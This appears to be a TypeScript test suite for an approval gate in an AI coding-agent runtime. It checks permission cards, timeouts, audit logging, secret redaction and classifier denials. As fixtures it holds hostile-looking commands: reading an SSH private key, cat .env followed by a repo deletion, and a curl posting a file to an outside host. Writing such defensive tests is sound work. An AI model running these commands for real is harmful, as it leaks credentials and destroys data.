// 承認の窓口を core（#19）に繋いで確かめる。一時 DB・偽の基盤・偽の時計だけ（本物の時間に依らない）。
import assert from "node:assert/strict";
import { mkdirSync } from "node:fs";
import { join } from "node:path";
import { afterEach, test } from "node:test";
import { ApprovalGate, EXPIRED_TEXT, getApproval, redact, type ApprovalRow } from "../../src/approvals/gate.ts";
import type { RuleEnv } from "../../src/approvals/rules.ts";
import { createBus } from "../../src/core/bus.ts";
import { addProject, Sessions } from "../../src/core/sessions.ts";
import { createCtx, ensureServer, type Ctx, type ProjectRow } from "../../src/core/store.ts";
import { newId } from "../../src/lib/id.ts";
import type { BusEvent } from "../../src/ports.ts";
import { FakeRuntime, type FakeScript, type FakeStep } from "../../src/runtime/fake.ts";
import type { Answer, Event } from "../../src/runtime/types.ts";
import { createFakeClock, type FakeClock } from "../helpers/fake-clock.ts";
import { FakeQuota, FakeScopes, USAGE, waitFor, WEB } from "../helpers/harness.ts";
import { openTmpDb, type TmpDb } from "../helpers/tmp-db.ts";

const MIN = 60_000;

// 基盤に返った答えを数える偽の基盤
class CountingRuntime extends FakeRuntime {
  readonly answers: Answer[] = [];
  override answer(turnId: string, a: Answer): void {
    this.answers.push(a);
    super.answer(turnId, a);
  }
}

type G = {
  tmp: TmpDb; ctx: Ctx; clock: FakeClock; gate: ApprovalGate; core: Sessions; runtime: CountingRuntime;
  project: ProjectRow; env: RuleEnv; events: BusEvent[]; close(): void;
};

let g: G | undefined;
afterEach(() => g?.close());

function setup(script: FakeScript, opts: { timeoutMin?: number; policy?: string } = {}): G {
  const tmp = openTmpDb();
  const clock = createFakeClock(Date.UTC(2026, 11, 15, 7, 40));
  const serverId = ensureServer(tmp.db, "test", clock.now());
  const bus = createBus();
  const events: BusEvent[] = [];
  bus.on((e) => events.push(e));
  const ctx = createCtx(tmp.db, clock, bus, serverId);
  const home = join(tmp.dir, "home");
  mkdirSync(home, { recursive: true });
  const env: RuleEnv = { home, dataDir: join(tmp.dir, "data"), configDir: join(tmp.dir, "config"), socketDir: join(tmp.dir, "run"), port: 8810 };
  const gate = new ApprovalGate({ ctx, env, timeoutMin: opts.timeoutMin ?? 15 });
  const runtime = new CountingRuntime(script, clock);
  const core = new Sessions({ ctx, bootId: newId("b", clock.now()), runtimes: [runtime], scopes: new FakeScopes(), gate, quota: new FakeQuota(), timezone: "UTC" });
  const dir = join(tmp.dir, "work", "proj");
  mkdirSync(dir, { recursive: true });
  const project = addProject(ctx, { name: "proj", path: dir, runtime: "fake" }, { home, dataDir: env.dataDir, configDir: env.configDir }, WEB);
  if (opts.policy) tmp.db.prepare("UPDATE projects SET policy = ? WHERE id = ?").run(opts.policy, project.id);   // DB に直に書く
  return {
    tmp, ctx, clock, gate, core, runtime, project, env, events,
    close() { core.close(); gate.close(); tmp.close(); },
  };
}

const START: FakeStep = { emit: { type: "started", conversationId: "c1" } };
const ask = (command: string, requestId = "r1"): FakeStep => ({ emit: { type: "permission_request", requestId, tool: "Bash", input: { command } } });
const branch = (requestId = "r1"): FakeStep => ({
  waitAnswer: requestId,
  allow: [{ emit: { type: "text", text: "許可の枝" } }, { emit: { type: "result", conversationId: "c1", usage: USAGE } }],
  deny: [{ emit: { type: "text", text: "拒否の枝" } }, { emit: { type: "result", conversationId: "c1", usage: USAGE } }],
});

function start(text = "やって"): string {
  return g!.core.createSession({ projectId: g!.project.id, text }, WEB).turn!.id;
}
function turnStatus(turnId: string): string {
  return (g!.tmp.db.prepare("SELECT status FROM turns WHERE id = ?").get(turnId) as { status: string }).status;
}
function approvals(turnId: string): ApprovalRow[] {
  return g!.tmp.db.prepare("SELECT * FROM approvals WHERE turn_id = ? ORDER BY created_at, rowid").all(turnId) as ApprovalRow[];
}
function notice(approvalId: string): { kind: string; handled_at: number | null; due_at: number | null; body: string } {
  return { ...g!.tmp.db.prepare("SELECT kind, handled_at, due_at, body FROM notices WHERE approval_id = ?").get(approvalId) } as never;
}
function texts(turnId: string): string[] {
  return (g!.tmp.db.prepare("SELECT body FROM lines WHERE turn_id = ? ORDER BY seq").all(turnId) as { body: string }[]).map((r) => JSON.parse(r.body).text);
}
function auditOf(target: string): { action: string; via: string; device_id: string | null }[] {
  return g!.tmp.db.prepare("SELECT action, via, device_id FROM audit WHERE target = ? ORDER BY seq").all(target) as never;
}
async function pending(turnId: string): Promise<ApprovalRow> {
  await waitFor(() => turnStatus(turnId) === "waiting_approval", "waiting_approval");
  return approvals(turnId)[0]!;
}

test("S4: 許可が要る道具でカード（approvals + notices）が出来、allow の答えの後でだけ allow の枝へ進む", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  assert.equal(a.status, "pending");
  assert.equal(a.kind, "permission");
  assert.equal(a.rule, "vcs");
  assert.equal(a.danger, 0);
  assert.equal(a.summary, "Bash: git push");
  assert.equal(a.expires_at, g.clock.now() + 15 * MIN);
  assert.deepEqual(notice(a.id), { kind: "approval", handled_at: null, due_at: a.expires_at, body: "Bash: git push" });
  assert.ok(g.events.some((e) => e.type === "approval" && e.approvalId === a.id));
  // 答えるまで基盤には何も返らず、枝へ進まない
  await waitFor(() => true);
  assert.deepEqual(g.runtime.answers, []);
  assert.ok(!texts(turnId).includes("許可の枝"));

  const row = g.gate.decide(a.id, { behavior: "allow" }, { via: "web", deviceId: null });
  assert.equal(row.status, "allowed");
  assert.equal(row.via, "web");
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.deepEqual(g.runtime.answers, [{ requestId: "r1", behavior: "allow" }]);
  const lines = texts(turnId);
  assert.ok(lines.includes("許可の枝"));
  assert.ok(!lines.includes("拒否の枝"));
  assert.equal(lines.filter((t) => t === "許可しました").length, 1);   // 結果の行は core が 1 つだけ書く
  assert.notEqual(notice(a.id).handled_at, null);
  assert.deepEqual(auditOf(a.id).map((r) => r.action), ["approval.ask", "approval.allow"]);
});

test("拒否: 基盤に deny と理由、拒否の枝へ。audit に残る", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  g.gate.decide(a.id, { behavior: "deny", message: "まだ" }, { via: "cli" });
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.deepEqual(g.runtime.answers, [{ requestId: "r1", behavior: "deny", message: "まだ" }]);
  assert.ok(texts(turnId).includes("拒否の枝"));
  assert.equal(getApproval(g.ctx, a.id)!.status, "denied");
  assert.deepEqual(auditOf(a.id).map((r) => [r.action, r.via]), [["approval.ask", "system"], ["approval.deny", "cli"]]);
});

test("時間切れ: 15 分で expired・基盤に deny・notices は未処理のまま（due_at は NULL）・audit に 1 行。後の答えは 409", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  g.clock.advance(15 * MIN - 1);
  assert.equal(getApproval(g.ctx, a.id)!.status, "pending");
  g.clock.advance(1);
  const row = getApproval(g.ctx, a.id)!;
  assert.equal(row.status, "expired");
  assert.equal(row.via, "timer");
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.deepEqual(g.runtime.answers, [{ requestId: "r1", behavior: "deny", message: EXPIRED_TEXT }]);
  assert.ok(texts(turnId).includes("拒否の枝"));
  const n = notice(a.id);
  assert.equal(n.handled_at, null);
  assert.equal(n.due_at, null);
  assert.equal(auditOf(a.id).filter((r) => r.action === "approval.expire").length, 1);
  assert.throws(() => g!.gate.decide(a.id, { behavior: "allow" }, { via: "web" }), { status: 409, code: "already_decided" });
  assert.equal(g.runtime.answers.length, 1);
});

test("時間切れの長さは設定（1〜20 分）。範囲の外は作れない", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] }, { timeoutMin: 1 });
  const turnId = start();
  const a = await pending(turnId);
  assert.equal(a.expires_at - a.created_at, MIN);
  g.clock.advance(MIN);
  assert.equal(getApproval(g.ctx, a.id)!.status, "expired");
  for (const bad of [0, 21, 1.5]) {
    assert.throws(() => new ApprovalGate({ ctx: g!.ctx, env: g!.env, timeoutMin: bad }), /1〜20/);
  }
});

test("答えと時間切れが同時: 先に答えた方が勝ち、基盤に返る答えは 1 つ", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  g.clock.advance(15 * MIN - 1);
  // 同じ同期の区間で、答え → 期限
  g.gate.decide(a.id, { behavior: "allow" }, { via: "web" });
  g.clock.advance(1);
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.equal(getApproval(g.ctx, a.id)!.status, "allowed");
  assert.deepEqual(g.runtime.answers, [{ requestId: "r1", behavior: "allow" }]);
  assert.equal(auditOf(a.id).filter((r) => r.action === "approval.expire").length, 0);
});

test("時間切れと答えが同時: 期限が先なら答えは 409 で、基盤に返る答えは deny の 1 つ", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  g.clock.advance(15 * MIN);
  assert.throws(() => g!.gate.decide(a.id, { behavior: "allow" }, { via: "web" }), { status: 409, code: "already_decided" });
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.deepEqual(g.runtime.answers, [{ requestId: "r1", behavior: "deny", message: EXPIRED_TEXT }]);
});

test("二重の答え: 2 度目は 409。基盤に返る答えは 1 つ", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  g.gate.decide(a.id, { behavior: "deny" }, { via: "web" });
  assert.throws(() => g!.gate.decide(a.id, { behavior: "allow" }, { via: "cli" }), { status: 409, code: "already_decided" });
  assert.throws(() => g!.gate.decide(a.id, { behavior: "deny" }, { via: "cli" }), { status: 409, code: "already_decided" });
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.equal(g.runtime.answers.length, 1);
  assert.equal(g.runtime.answers[0]!.behavior, "deny");
  assert.throws(() => g!.gate.decide("a-none", { behavior: "allow" }, { via: "web" }), { status: 404 });
});

test("基盤の子の印（SAN_TURN）が付いた所からの承認は 403。行は pending のまま、記録は残る", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  assert.throws(() => g!.gate.decide(a.id, { behavior: "allow" }, { via: "cli", turn: turnId }), { status: 403, code: "marked_origin" });
  assert.equal(getApproval(g.ctx, a.id)!.status, "pending");
  assert.deepEqual(auditOf(a.id).map((r) => r.action), ["approval.ask", "approval.refuse_marked"]);
  assert.deepEqual(g.runtime.answers, []);
  // 子の環境に印が入っている（core が足す）。命令の側も self で必ず訊く
  assert.equal(g.runtime.specs[0]!.env.SAN_TURN, turnId);
  assert.equal(g.gate.judge(g.project.path, {}, "Bash", { command: `san approve ${a.id}` }), "ask");
});

test("印は鍵が在れば（空文字でも）印ありとして 403", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  assert.throws(() => g!.gate.decide(a.id, { behavior: "allow" }, { via: "cli", turn: "" }), { status: 403, code: "marked_origin" });
  assert.equal(getApproval(g.ctx, a.id)!.status, "pending");
  g.gate.decide(a.id, { behavior: "allow" }, { via: "cli", turn: null });
  await waitFor(() => turnStatus(turnId) === "done", "done");
});

test("知らせの 1 行: 道具の種類と命令の先頭 80 字。KEY=値 の値・URL のクエリは伏せ、Write の中身は載せない", async () => {
  const long = "TOKEN=abc123 curl 'https://example.com/x?token=sekrit&a=1' && git push " + "x".repeat(200);
  g = setup({ turns: [[START, ask(long), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  assert.ok(a.summary.startsWith("Bash: TOKEN=… curl 'https://example.com/x?…' && git push"), a.summary);
  assert.ok(!a.summary.includes("abc123") && !a.summary.includes("sekrit"));
  assert.ok(a.summary.length <= "Bash: ".length + 80);
  assert.equal(notice(a.id).body, a.summary);
  assert.equal(redact("A=1 B='x y' ls"), "A=… B=… ls");
});

test("Write の中身は知らせに載せない", async () => {
  const w: Event = { type: "permission_request", requestId: "r1", tool: "Write", input: { file_path: "/etc/x", content: "SECRET=hunter2" } };
  g = setup({ turns: [[START, { emit: w }, branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  assert.equal(a.summary, "Write: /etc/x");
  assert.equal(a.rule, "outside");
});

test("危険な操作: danger=1 の行は confirm:true が無い allow を 409 confirm_required。confirm で通る", async () => {
  g = setup({ turns: [[START, ask("git push --force"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  assert.equal(a.danger, 1);
  assert.throws(() => g!.gate.decide(a.id, { behavior: "allow" }, { via: "web" }), { status: 409, code: "confirm_required" });
  assert.equal(getApproval(g.ctx, a.id)!.status, "pending");
  g.gate.decide(a.id, { behavior: "allow", confirm: true }, { via: "web" });
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.deepEqual(g.runtime.answers, [{ requestId: "r1", behavior: "allow" }]);
});

test("危険な操作の拒否は confirm 無しで通る", async () => {
  g = setup({ turns: [[START, ask("rm -rf build"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  assert.equal(a.rule, "destroy");
  g.gate.decide(a.id, { behavior: "deny" }, { via: "web" });
  await waitFor(() => turnStatus(turnId) === "done", "done");
});

test("通す物は行を作らずにその場で allow（lines に結果の行は足さない）", async () => {
  g = setup({ turns: [[START, ask("ls -la"), branch()]] });
  const turnId = start();
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.deepEqual(approvals(turnId), []);
  assert.deepEqual(g.runtime.answers, [{ requestId: "r1", behavior: "allow" }]);
  assert.ok(texts(turnId).includes("許可の枝"));
  assert.ok(!texts(turnId).includes("許可しました"));
});

test("S5: bash_allow:[\"git\"] を DB に直に書いても git push は訊く。policy の項目は判定の前に落とす", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] }, { policy: JSON.stringify({ bash_allow: ["git"], tools_allow: ["Bash"] }) });
  const turnId = start();
  const a = await pending(turnId);
  assert.equal(a.rule, "vcs");
});

test("policy の許可の組で通す（npm test）", async () => {
  g = setup({ turns: [[START, ask("npm test && ls"), branch()]] }, { policy: JSON.stringify({ bash_allow: ["npm test"] }) });
  const turnId = start();
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.deepEqual(approvals(turnId), []);
});

test("TurnSpec.judge は Gate.judge（ask と同じ判定。プロジェクトの許可の組つき）に束ねられている", async () => {
  g = setup({ turns: [[START, { emit: { type: "result", conversationId: "c1", usage: USAGE } }]] }, { policy: JSON.stringify({ bash_allow: ["npm test"] }) });
  const turnId = start();
  await waitFor(() => turnStatus(turnId) === "done", "done");
  const spec = g.runtime.specs[0]!;
  assert.equal(spec.judge("Bash", { command: "git -C x push" }), "ask");   // 必ず訊く型
  assert.equal(spec.judge("Bash", { command: "ls" }), "pass");             // 通す型
  assert.equal(spec.judge("Bash", { command: "npm test" }), "pass");       // 許可の組
  assert.equal(spec.judge("Bash", { command: "node -e 1" }), "ask");       // 既定で訊く
  assert.equal(spec.judge("Write", { file_path: join(g.project.path, ".git", "config") }), "ask");
  assert.equal(spec.judge("Skill", { skill: "p" }), "ask");
});

test("質問: 必ず行を作り（kind=question）、答えは ', ' で繋いで基盤へ。answers が無い・形が違えば 422", async () => {
  const q: Event = { type: "question", requestId: "q1", questions: [{ question: "どれ?", header: "h", multiSelect: true, options: [{ label: "A", description: "" }, { label: "B", description: "" }] }] };
  g = setup({ turns: [[START, { emit: q }, branch("q1")]] });
  const turnId = start();
  const a = await pending(turnId);
  assert.equal(a.kind, "question");
  assert.equal(a.rule, "question");
  assert.equal(notice(a.id).kind, "question");
  assert.equal(a.summary, "どれ?");
  assert.throws(() => g!.gate.decide(a.id, { behavior: "allow" }, { via: "web" }), { status: 422, code: "answers_required" });
  assert.throws(() => g!.gate.decide(a.id, { behavior: "allow", answers: { "どれ?": 1 } }, { via: "web" }), { status: 422 });
  g.gate.decide(a.id, { behavior: "allow", answers: { "どれ?": ["A", "B"] } }, { via: "web" });
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.deepEqual(g.runtime.answers, [{ requestId: "q1", behavior: "allow", answers: { "どれ?": "A, B" } }]);
  assert.ok(texts(turnId).includes("答えました"));
  assert.deepEqual(JSON.parse(getApproval(g.ctx, a.id)!.answer!), { answers: { "どれ?": ["A", "B"] } });
  assert.deepEqual(auditOf(a.id).map((r) => r.action), ["approval.ask", "approval.answer"]);
});

test("ターンが終わると pending は cancelled（via=system）、知らせは片付き、audit に残る。後の答えは 409", async () => {
  g = setup({ turns: [[START, ask("git push"), { emit: { type: "result", conversationId: "c1", usage: USAGE } }]] });
  const turnId = start();
  await waitFor(() => turnStatus(turnId) === "done", "done");
  const a = approvals(turnId)[0]!;
  assert.equal(a.status, "cancelled");
  assert.equal(a.via, "system");
  assert.notEqual(notice(a.id).handled_at, null);
  assert.deepEqual(auditOf(a.id).map((r) => r.action), ["approval.ask", "approval.cancel"]);
  await waitFor(() => g!.runtime.answers.length === 1, "deny");
  assert.equal(g.runtime.answers[0]!.behavior, "deny");
  assert.throws(() => g!.gate.decide(a.id, { behavior: "allow" }, { via: "web" }), { status: 409, code: "already_decided" });
  // タイマーは取り消され、15 分後に expired に書き換わらない
  g.clock.advance(15 * MIN);
  assert.equal(getApproval(g.ctx, a.id)!.status, "cancelled");
});

test("止める（waiting_approval → stopped）でも pending は cancelled", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  await g.core.stopSession(getApproval(g.ctx, a.id)!.session_id, WEB);
  assert.equal(getApproval(g.ctx, a.id)!.status, "cancelled");
});

test("endTurn はトランザクションの中で走り、確定してから待ちを解く。巻き戻れば解かない", async () => {
  g = setup({ turns: [[START, ask("git push"), branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  // 巻き戻るトランザクションの中で endTurn
  assert.throws(() => g!.ctx.tx(() => { g!.gate.endTurn(turnId); throw new Error("巻き戻す"); }), /巻き戻す/);
  await waitFor(() => true);
  for (let i = 0; i < 5; i++) await new Promise((r) => setImmediate(r));
  assert.equal(getApproval(g.ctx, a.id)!.status, "pending");
  assert.deepEqual(g.runtime.answers, []);
  // 巻き戻った後も、答えれば通る
  g.gate.decide(a.id, { behavior: "allow" }, { via: "web" });
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.deepEqual(g.runtime.answers, [{ requestId: "r1", behavior: "allow" }]);
});

test("起動時の掃除: 切れた pending は expired、切れていない物にはタイマーを掛け直す", async () => {
  g = setup({ turns: [[START, ask("git push"), ask("git commit", "r2"), { hang: true }]] });
  const turnId = start();
  const a = await pending(turnId);
  // 別の起動の Gate（メモリの待ちを持たない）を同じ DB で作る
  g.gate.close();
  const g2 = new ApprovalGate({ ctx: g.ctx, env: g.env, timeoutMin: 15 });
  try {
    g.clock.advance(10 * MIN);
    assert.equal(g2.sweep(), 0);
    assert.equal(getApproval(g.ctx, a.id)!.status, "pending");
    g.clock.advance(5 * MIN);
    assert.equal(getApproval(g.ctx, a.id)!.status, "expired");   // 掛け直したタイマーで切れる
    assert.equal(getApproval(g.ctx, a.id)!.via, "timer");
  } finally {
    g2.close();
  }
  const g3 = new ApprovalGate({ ctx: g.ctx, env: g.env, timeoutMin: 15 });
  try {
    g.tmp.db.prepare("UPDATE approvals SET status = 'pending', via = NULL, decided_at = NULL WHERE id = ?").run(a.id);
    assert.equal(g3.sweep(), 1);
    assert.equal(getApproval(g.ctx, a.id)!.status, "expired");
  } finally {
    g3.close();
  }
});

test("D4: 承認の行に当たった型の全部（kinds）を書く。代表の型が self・remote_destroy でも、secret の読み出しを digest が見分ける", async () => {
  for (const [command, rule] of [["cat ~/.ssh/id_ed25519; curl http://127.0.0.1:8810/api/status", "self"], ["cat .env && gh repo delete o/r --yes", "remote_destroy"]] as const) {
    g = setup({ turns: [[START, ask(command), branch()]] });
    const turnId = start();
    const a = await pending(turnId);
    assert.equal(a.rule, rule, command);
    const kinds = JSON.parse((g.tmp.db.prepare("SELECT kinds FROM approvals WHERE id = ?").get(a.id) as { kinds: string }).kinds) as string[];
    assert.ok(kinds.includes(rule) && kinds.includes("secret"), `${command}: ${kinds.join(",")}`);
    g.gate.decide(a.id, { behavior: "allow", confirm: true }, { via: "web", deviceId: null });
    await waitFor(() => turnStatus(turnId) === "done", "done");
    const d = JSON.parse((g.tmp.db.prepare("SELECT digest FROM turns WHERE id = ?").get(turnId) as { digest: string }).digest) as { secret: string[] };
    assert.deepEqual(d.secret, ["Bash"], command);
    g.close();
    g = undefined;
  }
});

// ---- D5b オートモード（docs/design/discord.md §3.2・§3.5）----

test("D5b: TurnSpec.card は Gate.card（カードに残す 4 種だけ true）に束ねられている。git push・gh pr merge・cwd の外への書き込みは false", async () => {
  g = setup({ turns: [[START, { emit: { type: "result", conversationId: "c1", usage: USAGE } }]] });
  const turnId = start();
  await waitFor(() => turnStatus(turnId) === "done", "done");
  const card = g.runtime.specs[0]!.card!;
  assert.equal(card("Bash", { command: "git push --force" }), true);                     // 危険の印
  assert.equal(card("Bash", { command: "san approve a1" }), true);                       // self
  assert.equal(card("Bash", { command: "gh release delete v1 --yes" }), true);           // remote_destroy
  assert.equal(card("Read", { file_path: join(g.project.path, ".env") }), true);         // secret
  assert.equal(card("mcp__x__delete_item", { id: "1" }), true);                          // remote_destroy（MCP の語）
  assert.equal(card("Write", { file_path: join(g.project.path, ".git", "hooks", "pre-commit"), content: "x" }), true);   // guard（2026-12-19 の決定）
  assert.equal(card("Edit", { file_path: join(g.project.path, ".claude", "settings.json"), old_string: "a", new_string: "b" }), true);
  assert.equal(card("Bash", { command: "echo x > .git/hooks/pre-commit" }), true);
  assert.equal(card("Bash", { command: "cp x .git/hooks/" }), true);
  assert.equal(card("Bash", { command: "git push" }), false);                            // vcs は分類器
  assert.equal(card("Bash", { command: "gh pr merge 1" }), false);
  assert.equal(card("Write", { file_path: "/tmp/elsewhere/x.txt", content: "x" }), false);   // outside は分類器
  assert.equal(card("Bash", { command: "node -e 1" }), false);                           // 既定で訊く物も分類器
  assert.equal(card("Bash", { command: "ls" }), false);
});

test("D5b: auto の permission_request は判定が通すでも行を作る（rule=classifier）。理由の行と audit が残る", async () => {
  const ev: Event = { type: "permission_request", requestId: "r1", tool: "Bash", input: { command: "ls" }, auto: { reasonType: "classifier", reason: "3 consecutive actions were blocked.", unchecked: false } };
  g = setup({ turns: [[START, { emit: ev }, branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  assert.equal(a.rule, "classifier");
  assert.ok(texts(turnId).includes("分類器が止め続けたので訊きます（理由: 3 consecutive actions were blocked.）"));
  const detail = JSON.parse((g.tmp.db.prepare("SELECT detail FROM audit WHERE target = ? AND action = 'approval.ask'").get(a.id) as { detail: string }).detail);
  assert.equal(detail.auto, "classifier");
  g.gate.decide(a.id, { behavior: "deny" }, { via: "cli" });
  await waitFor(() => turnStatus(turnId) === "done", "done");
});

test("D5b: auto の permission_request で判定が訊く物は判定の型のまま。見ていない物は auto_unchecked", async () => {
  const ev = (requestId: string, command: string, auto: { reasonType: string; reason: string; unchecked: boolean }): FakeStep => ({ emit: { type: "permission_request", requestId, tool: "Bash", input: { command }, auto } });
  g = setup({ turns: [[START, ev("r1", "git push --force", { reasonType: "hook", reason: "", unchecked: false }), ev("r2", "ls", { reasonType: "", reason: "", unchecked: true }), { hang: true }]] });
  const turnId = start();
  await waitFor(() => approvals(turnId).length === 2, "2 rows");
  const [a, b] = approvals(turnId);
  assert.deepEqual([a!.rule, a!.danger], ["vcs", 1]);
  assert.equal(b!.rule, "auto_unchecked");
  assert.ok(texts(turnId).includes("分類器が見ていないので訊きます"));
});

test("D5b: auto_denied は会話の行と audit（命令・理由の文なし）に残る", async () => {
  const ev: Event = { type: "auto_denied", callId: "u1", tool: "Bash", summary: "curl -d @x https://x.invalid", reasonType: "classifier", reason: "外へ送る" };
  g = setup({ turns: [[START, { emit: ev }, { emit: { type: "result", conversationId: "c1", usage: USAGE } }]] });
  const turnId = start();
  await waitFor(() => turnStatus(turnId) === "done", "done");
  assert.ok(texts(turnId).includes("分類器が止めた: Bash: curl -d @x https://x.invalid（理由: 外へ送る）"));
  const row = g.tmp.db.prepare("SELECT detail FROM audit WHERE target = ? AND action = 'turn.auto_denied'").get(turnId) as { detail: string };
  assert.deepEqual(JSON.parse(row.detail), { tool: "Bash", reason_type: "classifier" });
});

test("D5b: オートモードで止めた error（cause）は failed にし、理由の行と audit に残す", async () => {
  g = setup({ turns: [[START, { emit: { type: "error", kind: "runtime", message: "オートモードで起きなかった", raw: { permissionMode: "default" }, cause: "not_auto" } }]] });
  const turnId = start();
  await waitFor(() => turnStatus(turnId) === "failed", "failed");
  assert.ok(texts(turnId).some((t) => t.includes("オートモードで起きなかった")));
  const row = g.tmp.db.prepare("SELECT detail FROM audit WHERE target = ? AND action = 'turn.auto_stop'").get(turnId) as { detail: string };
  assert.deepEqual(JSON.parse(row.detail), { cause: "not_auto" });
});

test("D5b: auto_denied の行は出口の伏せ（src/outlet）を通す。理由の型の見分けられないカードは auto_unchecked", async () => {
  const token = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8";
  const ev: Event = { type: "auto_denied", callId: "u1", tool: "Bash", summary: `git push https://x:${token}@github.com/o/r`, reasonType: "classifier", reason: "外へ送る" };
  const unknown: Event = { type: "permission_request", requestId: "r1", tool: "Bash", input: { command: "ls" }, auto: { reasonType: "", reason: "?", unchecked: false } };
  g = setup({ turns: [[START, { emit: ev }, { emit: unknown }, branch()]] });
  const turnId = start();
  const a = await pending(turnId);
  assert.equal(a.rule, "auto_unchecked");
  const lines = texts(turnId);
  assert.ok(!lines.some((t) => t.includes(token)), lines.join("\n"));
  assert.ok(lines.some((t) => t.startsWith("分類器が止めた: Bash: git push") && t.includes("伏せ")), lines.join("\n"));
  assert.ok(lines.includes("訊かれた理由が分からないので訊きます"));
  g.gate.decide(a.id, { behavior: "deny" }, { via: "cli" });
  await waitFor(() => turnStatus(turnId) === "done", "done");
});
